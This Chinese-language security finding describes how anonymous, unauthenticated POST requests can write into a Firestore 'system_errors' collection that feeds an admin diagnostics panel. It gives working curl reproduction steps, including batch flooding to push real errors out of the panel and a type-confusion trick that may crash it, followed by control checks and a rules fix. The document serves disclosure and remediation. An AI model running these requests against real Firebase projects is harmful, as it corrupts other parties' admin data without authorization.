# Firestore system_errors 集合「完全无鉴权写入」复现

## 结论
目标 Firestore 安全规则对 `system_errors` 的 `create` 分支**没有** `request.auth != null` 校验：
不带任何 `Authorization` 头、URL 也不带 apiKey 的**纯匿名 POST** 即可创建文档并返回 200。

`system_errors` 是管理端 System Diagnostics / Live Error Radar 的独家数据源：线上 build 里为
`orderBy('timestamp','desc') + limit(50)` 全量读取，字段以 React 文本子节点渲染
（`h.message` → `<p>`、`h.stack` → `<pre>`、`h.context?.url`）。
因此互联网上任何人都可零成本污染管理员诊断面板：伪造报错名/消息/堆栈/URL/用户邮箱，
或灌 50+ 条把真实错误挤出展示位。

> 与同站「已认证用户写管理端集合」（`login_history` / `trades` 等：create=200、GET/DELETE=403，见条目
> `firestore-admin-collections-create-unconstrained-write-only`）是**不同规则分支**：
> 那条要自助注册拿 idToken；本条连账号都不需要，注册入口被关闭后依然可用。

## 前置条件
- 已知目标 Firestore **projectId**（公开值，从 `https://<TARGET>/__/firebase/init.json` 或主 bundle 的
  `firebaseConfig` 取，不要猜）。
- 无需 apiKey、无需账号/Token/Cookie，直连 `firestore.googleapis.com` 即可。
- 字段名从线上管理端 chunk 抄（`message` / `stack` / `name` / `timestamp` / `context{url,userEmail,...}` / `status`），不要编。

## 复现步骤

### 0) 取 projectId
```bash
curl -sS https://<TARGET>/__/firebase/init.json
# -> {"projectId":"<PID>", ...}
```

### 1) 匿名 create（核心判据）
```bash
curl -sS -w '\nHTTP %{http_code}\n' -X POST \
  "https://firestore.googleapis.com/v1/projects/<PID>/databases/(default)/documents/system_errors" \
  -H 'Content-Type: application/json' \
  -d '{"fields":{
        "message":{"stringValue":"QA-ANONPROBE-<ts>"},
        "stack":{"stringValue":"probe"},
        "name":{"stringValue":"ProbeError"},
        "timestamp":{"timestampValue":"2026-11-10T20:00:39Z"},
        "status":{"stringValue":"unresolved"}}}'
# 期望 200：
# {"name":"projects/<PID>/databases/(default)/documents/system_errors/<DOCID>",
#  "fields":{...},"createTime":"..."}
```
关键：**不发 Authorization 头，URL 里也不带 `?key=`**。

### 2) 复现第二次 + 批量
同 body 再发一次（换 timestamp / 换 message 标记），再循环 N 次即可灌满 `limit(50)`。
判据：每次都是 200 且返回不同的 `<DOCID>`。

### 3) 阳性 / 阴性对照（排除网关、网络、token 假象）
```bash
# a) 匿名读一个公开集合：应 200 —— 证明裸匿名请求被 Firestore 正常处理
curl -sS -w '\nHTTP %{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/<PID>/databases/(default)/documents/settings?pageSize=1"

# b) 匿名读刚创建的 doc：应 403 PERMISSION_DENIED —— 证明只放了写、读仍拦
curl -sS -w '\nHTTP %{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/<PID>/databases/(default)/documents/system_errors/<DOCID>"

# c) 带普通账号 idToken 对其它集合 create：应 403 —— 证明请求形态与 token 链路正常，
#    200 是 system_errors 专属缺口（该次 build 已收紧 verifications/deposits/withdrawals/messages/users）
curl -sS -w '\nHTTP %{http_code}\n' -X POST \
  "https://firestore.googleapis.com/v1/projects/<PID>/databases/(default)/documents/verifications" \
  -H "Authorization: Bearer <IDT>" -H 'Content-Type: application/json' \
  -d '{"fields":{"status":{"stringValue":"pending"}}}'
```

### 4) 管理端汇点核对
```bash
# 从 index.html / asset-manifest 找线上 Admin chunk
grep -o 'system_errors' Admin-*.js      # gn(Sn(qt,"system_errors"),mi("timestamp","desc"),za(50))
grep -o 'toLocaleString' Admin-*.js     # h.timestamp?.toDate().toLocaleString()
```
确认读取侧是全量 `orderBy(timestamp,desc) limit 50` + 文本渲染。若存在 `dangerouslySetInnerHTML`
或 `href` 直赋，再单独评估 XSS；本类缺口本身只算数据完整性/写权限越界。

## 影响与边界（如实）
- **实锤**：匿名 create → 200 落库，可重复、可批量（两条独立 docId）。
- **风险（未在目标侧直接观测，不得写成实锤）**：Admin 渲染 `h.timestamp?.toDate()`。若写入
  `stringValue` 型 timestamp，Firestore 类型序 string > timestamp，会排在 desc 前 50 内被取出，
  `.toDate` 不存在 → TypeError，可崩诊断组件。
- **不构成读取管理员数据的等价入口**：管理员是否打开该面板不可控。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 401 / 403 UNAUTHENTICATED | 规则已要求 `request.auth`，或项目开了 App Check 强制 |
| 404 NOT_FOUND | projectId 或 database id 取错（非 `(default)` 库要写库名） |
| 400 INVALID_ARGUMENT | typed value 写错；`integerValue` 必须是字符串；`timestampValue` 必须 RFC3339 |
| 403 且匿名 GET settings 也 403 | 目标整体禁匿名 REST，需先拿 apiKey/token；本条不适用 |
| 200 但管理端看不到 | 站点换了新 build / 集合名或数据源口径改了，回 bundle 复核集合名 |
| 409 ALREADY_EXISTS | 指定了 `documentId` 且撞车，换随机后缀或干脆不指定 |

## 修复建议
```
match /system_errors/{doc} {
  allow create: if false;          // 诊断/审计集合一律禁止客户端写，
                                   // 改由 Cloud Functions（Admin SDK，绕过规则）落库
  allow read:   if isAdmin();      // 或 request.auth.token.admin == true
}
```
若要保留客户端上报，至少加 `request.auth != null` + 字段白名单 + 长度上限。

## 脱敏
本文不含 apiKey / idToken / 密码；projectId 为前端公开值。